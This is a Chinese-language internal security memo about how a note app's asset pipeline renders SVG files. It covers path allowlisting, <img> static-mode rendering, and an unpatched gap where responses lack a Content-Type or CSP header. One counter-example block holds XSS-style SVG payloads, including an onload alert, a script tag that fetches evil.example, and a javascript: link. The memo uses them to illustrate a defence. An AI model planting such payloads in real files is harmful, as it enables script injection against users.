# SVG 策略备忘（T-50）：nova-asset 白名单内 SVG 的安全口径

**结论**
1. 库内 SVG 只经 `<img>`（编辑器图节点 / 内联 html 图 / 预览的 `data:` URL）呈现。浏览器对 `<img>` 载荷里的 SVG 强制**静态模式**：脚本不执行、事件属性失效、外域引用不加载。这是首要收口——不依赖对 SVG 文件内容做清洗。
2. nova 不改写 SVG 内容（无 sanitize/重写层）：入口白名单（Rust）+ 渲染静态模式（前端）+ html 白名单正则（编辑器）三层代替。
3. 已知缺口：壳层 loopback 对 asset 响应未回 `Content-Type`/CSP，顶层导航（绕过 `<img>` 的路径）依赖 Chromium 嗅探。修复登记 TASKS（desktop 壳域），口径 = **顶层导航不得以活动文档呈现 SVG**。

## 一、入口与协议层（Rust，路径安全唯一收口）

`app/src-tauri/src/attachments.rs`：

- 扩展名白名单 `IMAGE_EXTS = ["png","jpg","jpeg","gif","webp","svg","bmp"]`，SVG 在册；MIME `image/svg+xml`。
- `asset_path`：拒绝绝对路径 / 反斜杠 / 盘符 / 空段 / `.` `..` / 点开头段；`canonicalize` 后必须仍在库根内且是文件，违规一律 404。
- 资产读取走 `__asset_serve`（sidecar 内部命令，`authorize` 授权 root）；壳层 loopback 只回源字节，无本地盘读。

## 二、渲染层（前端三面，全部 `<img>`）

| 渲染面 | 载荷方式 | 位置 |
| --- | --- | --- |
| 编辑器图节点 `![](...)` | `<img>`（Milkdown image） | MarkdownEditor |
| 内联 html 图（宽度拖拽产物） | 严格白名单正则匹配后 `createElement('img')` | `novaHtmlImg`（MarkdownEditor:210 起） |
| 附件预览 | `data:<mime>;base64` 喂 `<img>` | FilePreview `PreviewBody` |
| PicGo 图床回链（T-48） | `![](https://…)` 外域 URL → 同一图节点 `<img>` | 粘贴管线 |

内联 html 的注入面：`IMG_HTML_RE = /^<img src="([a-zA-Z0-9_/.%?=&:#-]+)"(?: width="(\d{1,4})")?>$/`——字符集无引号、无空格、无尖括号，无法注入属性或标签；不匹配的 html 值按纯文本渲染（不进 DOM 解析）。

## 三、静态模式行为边界（`<img>` 载荷，HTML 规范强制）

**失效（写文档时不要指望生效）**：`<script>`、`on*` 事件属性（`onload`/`onclick`…）、外域引用（`xlink:href` / `href` / `<use xlink:href="http://…">` / 外域 CSS、字体）、表单与交互。

**允许（正例）**：绘制元素 `path`/`rect`/`circle`/`text` 与 `viewBox`/`fill`/`stroke`；SMIL 与 SVG 内 CSS 动画；SVG 内 `data:` 内嵌资源；`<title>` 提示。

```xml
<!-- 正例：纯绘制，静态模式与对象嵌入两可 -->
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24">
  <rect x="2" y="2" width="20" height="20" rx="4" fill="#2563eb"/>
  <path d="M7 12l4 4 6-8" stroke="#fff" stroke-width="2" fill="none"/>
</svg>

<!-- 反例：以下元素/属性在 <img> 静态模式一律哑火（不报错、不执行） -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <script>fetch('http://evil.example')</script>
  <image href="http://evil.example/track.png"/>
  <a href="javascript:alert(1)"><text x="0" y="10">点我</text></a>
</svg>
```

## 四、给人看的口径（分享/协作）

- 往库里放 SVG = 当静态图对待；里面的脚本/交互/外域资源不会运行。
- 外部收来的 SVG 不清洗直接入库是安全的（渲染面已保证）；但**不要**新增「在浏览器里以文档方式打开 SVG 附件」类入口——那是顶层导航，见下节缺口。

## 五、已知缺口与跟进

- 现状：`desktop/src/main/loopback.ts` 的 nova-asset 分支 `res.end(Buffer)` 未设置任何响应头——sidecar 回传的 `mime` 被丢弃，无 `Content-Type`、无 CSP（对比：nova-plugin 分支有封锁型 CSP + no-store；文件头注释宣称的 asset 60s 缓存头也未落）。
- 影响：仅当 asset URL 被喂给**顶层导航**（如当外链打开、地址栏直达）时，Chromium 无类型嗅探可能把 SVG 标记按 HTML 呈现，脚本理论可执行。应用内全部常规展示路径走 `<img>`，不受影响。
- 修复口径：壳层补 `Content-Type`（用 sidecar 回传的 mime）+ `Content-Security-Policy: sandbox`（禁脚本/同源），顺手补缓存头与注释对齐。已登记 TASKS（desktop 壳域，插件批禁触）。
